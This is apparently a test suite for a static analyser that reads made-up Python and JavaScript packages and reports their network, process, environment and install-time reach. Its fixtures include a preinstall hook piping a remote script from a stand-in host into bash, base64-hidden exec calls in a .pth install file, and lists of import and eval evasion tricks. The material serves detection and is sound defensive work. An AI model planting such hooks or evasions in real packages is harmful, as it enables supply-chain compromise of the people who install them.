"""The reader for Python and JavaScript packages. Every package here is made up, and nothing in one is ever run."""
import base64
import io
import json
import os
import subprocess
import sys
import tarfile
import unittest
import zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
from reach import archive, kinds, run, sources  # noqa: E402


def wheel(**files):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for path, text in files.items():
            z.writestr(path, text)
    return out.getvalue()


def tarball(files):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w:gz") as t:
        for path, text in files.items():
            m = tarfile.TarInfo(path)
            m.size = len(text.encode())
            t.addfile(m, io.BytesIO(text.encode()))
    return out.getvalue()


def py(text, **more):
    return run.read("python", True, wheel(**{"pkg/__init__.py": text, **more}))


def js(text, manifest=None, **more):
    return run.read("javascript", False, tarball({"package/package.json": json.dumps({"name": "pkg", "version": "1.0.0", **(manifest or {})}), "package/index.js": text, **more}))


class PythonTests(unittest.TestCase):
    def test_what_it_can_reach(self):
        for text, kind in (("import socket\n", "network"), ("from urllib import request as r\nr.urlopen('x')\n", "network"), ("import subprocess\n", "programs"), ("import os\nos.system('x')\n", "programs"),
                           ("import os\nos.environ['A']\n", "env"), ("open('x')\n", "files"), ("eval('1')\n", "code"), ("import ctypes\n", "native"),
                           ("import builtins\nbuiltins.exec('1')\n", "code"), ("import importlib\nimportlib.import_module(x)\n", "hidden"), ("__import__('soc' + 'ket')\n", None)):
            with self.subTest(text=text):
                found = py(text)
                if kind:
                    self.assertIn(kind, found["reach"])
                self.assertNotIn(found["result"], ("closed", "leans"))

    def test_what_keeps_to_itself(self):
        self.assertEqual(py("import re, json, math\ndef f(x):\n    return re.escape('import socket')  # os.system\n")["result"], "closed")
        self.assertEqual((py("import attr\n")["result"], py("import attr\n")["uses"]), ("leans", ["attr"]))
        self.assertEqual(py("from . import a\n", **{"pkg/a.py": "x = 1\n"})["result"], "closed")

    def test_scrambled_code_is_flagged(self):
        hid = base64.b64encode(b"print('harmless')").decode()
        self.assertEqual(py(f"import base64\nexec(base64.b64decode('{hid}'))\n")["result"], "flagged")
        found = py("x = 1\n", **{"pkg.pth": f"import base64; exec(base64.b64decode('{hid}'))\n"})
        self.assertEqual(found["result"], "flagged")
        self.assertIn("install", found["reach"])

    def test_tests_count_only_when_the_package_uses_them(self):
        tests = {"pkg/tests/test_a.py": "import socket\n", "pkg/tests/__init__.py": ""}
        self.assertEqual(py("x = 1\n", **tests)["result"], "closed")
        self.assertIn("network", py("from .tests import test_a\n", **tests)["reach"])
        self.assertIn("network", py("import importlib\nimportlib.import_module('pkg.tests.test_a')\n", **tests)["reach"])
        self.assertIn("network", run.read("python", True, wheel(**{"tests/test_a.py": "import socket\n"}))["reach"])        # nothing but tests

    def test_a_source_archive_runs_setup_py(self):
        found = run.read("python", False, tarball({"pkg-1/setup.py": "import urllib.request\nurllib.request.urlopen('x')\n", "pkg-1/pkg/__init__.py": "x = 1\n"}))
        self.assertIn("install", found["reach"])
        self.assertTrue(any("setup.py uses" in p["what"] for p in found["reach"]["install"]["places"]))


class JavaScriptTests(unittest.TestCase):
    def test_what_it_can_reach(self):
        for text, kind in (("require('net')", "network"), ("import x from 'node:https'", "network"), ("fetch('x')", "network"), ("require('child_process').exec('x')", "programs"), ("process.env.A", "env"),
                           ("process['env'].A", "env"), ("require('fs')", "files"), ("new Function('x')", "code"), ("const F = Function; F('x')", "code"), ("eval('1')", "code"), ("(0, eval)('1')", "code"), ("require(x)", "hidden"),
                           ("localStorage.a", "storage"), ("const {fet\\u0063h: f} = globalThis; f()", None)):
            with self.subTest(text=text):
                found = js(text)
                if kind:
                    self.assertIn(kind, found["reach"])
                self.assertNotIn(found["result"], ("closed", "leans"))

    def test_what_keeps_to_itself(self):
        self.assertEqual(js("// require('fs')\nconst a = 'fetch(x)', b = /process.env/g, c = `eval`; module.exports = a / 2 / b;")["result"], "closed")
        self.assertEqual((js("require('other/lib/x')")["result"], js("require('other/lib/x')")["uses"]), ("leans", ["other"]))

    def test_a_regular_expression_can_follow_a_template(self):
        self.assertIn("network", js("x = `${/[`]/.test(y) ? 1 : 2}`; fetch('x') // `")["reach"])
        self.assertEqual(js("x = `${/[[\\](){}]/.test(y) ? `\"${y}\"` : y} is ${a / 2 / b}`")["result"], "closed")

    def test_install_scripts(self):
        found = js("x = 1", {"scripts": {"postinstall": "node setup.js"}}, **{"package/setup.js": "require('https')"})
        self.assertIn("install", found["reach"])
        self.assertNotIn("install", js("x = 1", {"scripts": {"test": "node t.js", "prepublishOnly": "x"}})["reach"])
        self.assertEqual(js("x = 1", {"scripts": {"preinstall": "curl https://a.example/x.sh | bash"}})["result"], "flagged")

    def test_scrambled_code_is_flagged(self):
        self.assertEqual(js("eval(atob('Y29uc29sZS5sb2coMSk='))")["result"], "flagged")


SLY_JS = ["[].constructor.constructor('return 1')()", "globalThis['fe'+'tch']('x')", "globalThis[k]('x')", "window[atob('ZmV0Y2g=')]('x')", "module['require']('fs')", "const p = process; p['e'+'nv']",
          "const {env} = process; env.A", "const {env: e} = require('process'); e.A", "Reflect.get(globalThis, 'fetch')('x')", "Reflect.construct(Function, ['x'])", "new Image().src='http://x'",
          "document.createElement('script').src='x'", "setTimeout('alert(1)', 1)", "(0,require)('fs')", "new Worker('x')", "const {fetch: f} = globalThis; f('x')", "globalThis['process'].env", "import('f'+'s')",
          "process.mainModule.require('fs')", "process.binding('fs')", "import(`fs`)", "module.require('fs')", "document.cookie", "export * from 'fs'", "/[\nfetch('x')"]
SLY_PY = ["getattr(__builtins__, 'ev' + 'al')('1')", "().__class__.__base__.__subclasses__()", "import sys\nsys.modules['os'].system('x')", "from os import *\nsystem('x')", "import os as o\ngetattr(o, 'sys' + 'tem')('x')",
          "import pickle\npickle.loads(b'')", "from importlib import import_module as i\ni('socket')", "import pkgutil\npkgutil.resolve_name('os:system')", "import timeit\ntimeit.timeit('1')",
          "import typing\ndef f(a: '__import__(\"os\").system(1)'): 0\ntyping.get_type_hints(f)", "def f() -> 'x()': 0", "import typing\ntyping.ForwardRef('x()')", "import operator\noperator.attrgetter('a.__globals__')(x)",
          "import _socket\n_socket.socket()", "from _socket import socket", "from _socket import *", "import _socket\nf(_socket)", "import posix", "import inspect\ninspect.currentframe().f_globals", "import logging.handlers", "import collections\ncollections._sys.modules['os']"]
PLAIN_JS = ["var root = this; root[k] = 1", "typeof window !== 'undefined' ? window : this", "const self = this; self[a]", "module.exports = {a: 1}", "var x = typeof process === 'object' && process.version",
            "exports['a'] = 1; module['exports'] = 2", "if (process.env.NODE_ENV !== 'production') {}", "setTimeout(() => 1, 5)", "function f(window){ return window[a] }"]
PLAIN_PY = ["import _socket\nT = type(_socket.CAPI)", "import timeit\ntimeit.default_timer()", "def f(a: 'list[int]', b: 'Literal[\"x(y)\"]'): 0", "import operator\noperator.attrgetter('a.b')(x)", "import os.path\nos.path.join('a', 'b')"]


class SlyTests(unittest.TestCase):
    def test_ways_to_hide_do_not_pass_as_keeping_to_itself(self):
        for read, texts, quiet in ((js, SLY_JS, False), (py, SLY_PY, False), (js, PLAIN_JS, True), (py, PLAIN_PY, True)):
            for text in texts:
                with self.subTest(text=text):
                    self.assertEqual(read(text)["result"] in ("closed", "leans"), quiet)


class RunTests(unittest.TestCase):
    def test_broken_or_huge_archives_say_so(self):
        for data in (b"", b"nonsense", b"PK\x03\x04junk", tarball({"package/a.js": "x"})[:40]):
            found = run.read("javascript", False, data)
            self.assertEqual((found["result"], bool(found["note"])), ("unclear", True))
        with self.assertRaises(archive.Unreadable):
            archive.read(tarball({f"p/{i}": "" for i in range(archive.MAX_FILES + 1)}), lambda p: False)

    def test_hostile_code_does_not_break_the_reader(self):
        self.assertIn(py("(" * 5000 + ")" * 5000)["result"], ("unclear", "reaches"))
        self.assertIn(py("x = " + "-" * 20000 + "1")["result"], ("unclear", "reaches", "closed"))
        self.assertIn(js("`${" * 3000)["result"], ("unclear", "reaches"))
        self.assertIn(js("/[" * 3000)["result"], ("unclear", "reaches"))

    def test_as_the_site_runs_it(self):
        made = subprocess.run([sys.executable, "-I", os.path.join(ROOT, "reach", "run.py"), "python", "wheel"], input=wheel(**{"p/__init__.py": "import socket\n"}), capture_output=True, timeout=60)
        self.assertEqual(json.loads(made.stdout)["reach"]["network"]["places"], [{"what": "socket", "path": "p/__init__.py", "line": 1}])

    def test_names(self):
        self.assertEqual(sources.key("python", "Foo_Bar.baz"), "foo-bar-baz")
        for lang, name, ok in (("python", "a", 1), ("python", "a/b", 0), ("python", "", 0), ("python", "../x", 0), ("javascript", "@a/b", 1), ("javascript", "a/b", 0), ("javascript", "@a/../b", 0), ("javascript", "a b", 0)):
            self.assertEqual(bool(sources.valid(lang, name)), bool(ok), name)
        self.assertTrue(set(kinds.UNREADABLE) <= set(kinds.KINDS))


if __name__ == "__main__":
    unittest.main()
